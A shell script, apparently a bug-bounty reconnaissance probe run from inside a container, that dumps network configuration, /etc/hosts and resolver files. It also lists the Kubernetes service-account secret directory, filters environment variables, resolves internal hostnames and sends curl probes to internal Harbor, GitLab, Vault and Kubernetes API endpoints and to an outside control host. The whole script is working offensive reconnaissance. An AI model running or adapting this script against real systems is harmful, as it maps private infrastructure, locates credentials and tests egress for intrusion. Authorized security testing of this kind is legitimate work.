#!/bin/sh
M=VJ7B
H='X-Bug-Bounty: Beltas'
echo "== $M $(date -u 2>/dev/null)"
echo "HOST=$(hostname) UID=$(id -u 2>/dev/null) PWD=$(pwd)"
echo "-- addr"; ip -o addr 2>&1 | head -8
echo "-- route"; ip route 2>&1 | head -8
echo "-- arp"; cat /proc/net/arp 2>&1 | head -8
echo "-- resolv"; cat /etc/resolv.conf 2>&1 | tr '\n' '|'; echo
echo "-- hosts"; cat /etc/hosts 2>&1 | tr '\n' '|'; echo
echo "-- sa"; ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>&1 | head -5
echo "-- caps"; grep -E 'CapEff|CapBnd' /proc/self/status 2>&1
echo "-- mountinfo"; head -4 /proc/self/mountinfo 2>&1
echo "-- bin"; for b in curl wget nc python3 node openssl getent dig; do command -v $b 2>/dev/null; done | tr '\n' ' '; echo
echo "-- env"; env 2>/dev/null | grep -iE 'kube|proxy|host' | head -10
echo "-- dns lookups"
for n in harbor.timeweb.net gitlab.timeweb.net directus-twtech.timeweb.net buildkit-pods.default.svc.cluster.local kubernetes.default.svc; do
  printf '%s -> ' "$n"; (getent hosts "$n" 2>/dev/null || node -e "require('dns').lookup('$n',(e,a)=>console.log(e?('ERR '+e.code):a))" 2>/dev/null) | tr '\n' ' '; echo
done
P() {
  n=$1; u=$2
  o=$(curl -sS -k -m 8 -H "$H" -o /tmp/vo -w '%{http_code}:%{time_total}:%{size_download}:%{remote_ip}' "$u" 2>/tmp/ve); r=$?
  echo "$n rc=$r $o err=$(tr -d '\n' < /tmp/ve | head -c 90) body=[$(head -c 130 /tmp/vo 2>/dev/null | tr -d '\r\n')]"
}
echo "-- probes"
P egress-ctl  http://2.26.122.64:3000/vj7ctl
P lab-allowed http://192.168.4.72:8000/
P directus    http://192.168.3.152/server/health
P harbor      http://192.168.1.98/api/v2.0/systeminfo
P harbor-name http://harbor.timeweb.net/api/v2.0/systeminfo
P gitlab      https://192.168.4.2/api/v4/projects?per_page=1
P gitlab-name https://gitlab.timeweb.net/api/v4/projects?per_page=1
P vault       https://192.168.0.153:8200/v1/sys/seal-status
P kubeapi     https://10.96.0.1/version
P kube-name   https://kubernetes.default.svc/version
P bksvc       http://buildkit-pods.default.svc.cluster.local:1234/
echo "== $M done"
